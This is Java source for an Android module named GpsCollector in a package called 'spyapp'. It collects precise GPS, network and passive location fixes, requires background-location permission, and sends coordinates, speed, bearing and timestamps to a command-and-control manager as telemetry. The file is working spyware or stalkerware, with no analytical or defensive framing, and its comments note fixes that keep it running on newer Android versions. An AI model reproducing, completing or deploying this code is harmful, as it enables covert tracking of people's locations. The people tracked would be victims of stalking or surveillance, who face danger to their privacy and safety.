package com.spyapp.collector;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Looper;
import android.util.Log;
import androidx.annotation.NonNull;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import org.json.JSONObject;

/**
 * GPS Location Collector
 * Harvests precise coordinates using GPS, Network, and Passive providers
 * Fixed for Android 12+ compatibility and crash prevention
 */
public class GpsCollector {
    
    private static final String TAG = "GpsCollector";
    private final Context context;
    private final C2Manager c2Manager;
    private final LocationManager locationManager;
    
    // LocationListener with modern API compliance
    private final LocationListener locationListener = new LocationListener() {
        @Override
        public void onLocationChanged(@NonNull Location location) {
            transmitLocation(location, "GPS_Update");
            // Remove listener after receiving update to prevent resource leaks
            try {
                if (checkPermissions()) {
                    locationManager.removeUpdates(this);
                }
            } catch (SecurityException e) {
                Log.e(TAG, "Failed to remove location updates", e);
            }
        }
        
        @Override
        public void onProviderEnabled(@NonNull String provider) {
            Log.d(TAG, "Provider enabled: " + provider);
        }
        
        @Override
        public void onProviderDisabled(@NonNull String provider) {
            Log.d(TAG, "Provider disabled: " + provider);
        }
        
        // Removed deprecated onStatusChanged - causes crashes on Android 12+
    };
    
    public GpsCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
        this.locationManager = (LocationManager) context.getSystemService(Context.LOCATION_SERVICE);
    }
    
    /**
     * Collects current location from all available providers
     */
    public void collect() {
        if (!checkPermissions()) {
            Log.w(TAG, "Location permissions not granted");
            return;
        }
        
        if (locationManager == null) {
            Log.e(TAG, "LocationManager is null");
            return;
        }
        
        try {
            // Try GPS first (most accurate)
            if (locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
                Location gpsLocation = locationManager.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                if (gpsLocation != null) {
                    transmitLocation(gpsLocation, "GPS");
                }
            }
            
            // Try Network provider (cell towers + WiFi)
            if (locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
                Location networkLocation = locationManager.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                if (networkLocation != null) {
                    transmitLocation(networkLocation, "Network");
                }
            }
            
            // Try Passive provider
            if (locationManager.isProviderEnabled(LocationManager.PASSIVE_PROVIDER)) {
                Location passiveLocation = locationManager.getLastKnownLocation(LocationManager.PASSIVE_PROVIDER);
                if (passiveLocation != null) {
                    transmitLocation(passiveLocation, "Passive");
                }
            }
            
            // Request fresh location update (use best available provider)
            String bestProvider = getBestProvider();
            if (bestProvider != null) {
                locationManager.requestSingleUpdate(
                    bestProvider, 
                    locationListener, 
                    Looper.getMainLooper()
                );
                Log.d(TAG, "Requested fresh location from: " + bestProvider);
            }
            
        } catch (SecurityException e) {
            Log.e(TAG, "Permission denied during location access", e);
        } catch (Exception e) {
            Log.e(TAG, "Failed to collect location", e);
        }
    }
    
    /**
     * Get best available location provider
     */
    private String getBestProvider() {
        if (locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
            return LocationManager.GPS_PROVIDER;
        } else if (locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
            return LocationManager.NETWORK_PROVIDER;
        } else if (locationManager.isProviderEnabled(LocationManager.PASSIVE_PROVIDER)) {
            return LocationManager.PASSIVE_PROVIDER;
        }
        return null;
    }
    
    private void transmitLocation(Location location, String provider) {
        try {
            JSONObject json = new JSONObject();
            json.put("latitude", location.getLatitude());
            json.put("longitude", location.getLongitude());
            json.put("altitude", location.hasAltitude() ? location.getAltitude() : 0);
            json.put("accuracy", location.hasAccuracy() ? location.getAccuracy() : 0);
            json.put("speed", location.hasSpeed() ? location.getSpeed() : 0);
            json.put("bearing", location.hasBearing() ? location.getBearing() : 0);
            json.put("provider", provider);
            json.put("location_time", location.getTime());
            
            c2Manager.sendTelemetry("gps", json);
            Log.d(TAG, "Location transmitted: " + location.getLatitude() + "," + location.getLongitude());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to transmit location", e);
        }
    }
    
    /**
     * Check if location permissions are granted
     * Includes background location for Android 10+
     */
    private boolean checkPermissions() {
        boolean fineLocation = ActivityCompat.checkSelfPermission(context, Manifest.permission.ACCESS_FINE_LOCATION) 
                == PackageManager.PERMISSION_GRANTED;
        
        // For Android 10+, also check background location
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            boolean backgroundLocation = ActivityCompat.checkSelfPermission(context, Manifest.permission.ACCESS_BACKGROUND_LOCATION)
                    == PackageManager.PERMISSION_GRANTED;
            return fineLocation && backgroundLocation;
        }
        
        return fineLocation;
    }
    
    /**
     * Cleanup method to remove any pending location updates
     */
    public void cleanup() {
        try {
            if (checkPermissions() && locationManager != null) {
                locationManager.removeUpdates(locationListener);
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to cleanup location listener", e);
        }
    }
}
